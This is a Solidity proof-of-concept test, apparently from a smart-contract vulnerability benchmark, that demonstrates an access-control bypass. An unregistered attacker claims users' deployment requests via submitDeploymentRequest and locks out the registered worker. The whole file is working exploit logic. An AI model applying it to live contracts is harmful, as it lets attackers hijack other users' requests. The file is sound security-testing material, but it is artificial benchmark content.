// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_149_L12_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private constant USER = address(0x1234);
    address private constant ATTACKER = address(0xBAD);
    address private constant WORKER = address(0xB0B);

    function _createAgentRequest(address u, bytes32 pid, uint256 tokenId) private returns (bytes32) {
        vm.prank(u);
        return blueprint.createAgentWithNFT(pid, "proposal", address(0), "server", tokenId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(USER, 1);
        nft.mint(USER, 2);
        nft.mint(USER, 3);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 pid3 = bytes32(uint256(3));

        bytes32 req1 = _createAgentRequest(USER, pid1, 1);
        bytes32 req2 = _createAgentRequest(USER, pid2, 2);
        bytes32 req3 = _createAgentRequest(USER, pid3, 3);

        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        // Probe before: legitimate registered worker claims a fresh request.
        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerClaims",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legitimate claim before attack failed");

        // Attack: unregistered attacker claims a fresh request.
        vm.prank(ATTACKER);
        (bool okAttack,) = address(blueprint).call(
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertTrue(okAttack, "attacker claim failed");

        (, address deployWorker2) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker2, ATTACKER, "attacker did not become deploy worker");

        // Probe after: legitimate worker cannot claim the same fresh request anymore.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerClaims",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "legitimate claim after attack should revert");

        // Access-control bypass: unregistered caller can claim another fresh request.
        bool bypassOk = _bypass(
            "unregisteredWorkerClaimsRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid3, req3)
        );
        assertTrue(bypassOk, "bypass failed");

        (, address deployWorker3) = blueprint.requestDeploymentStatus(req3);
        assertTrue(deployWorker3 != address(0), "bypass did not assign a worker");
    }
}
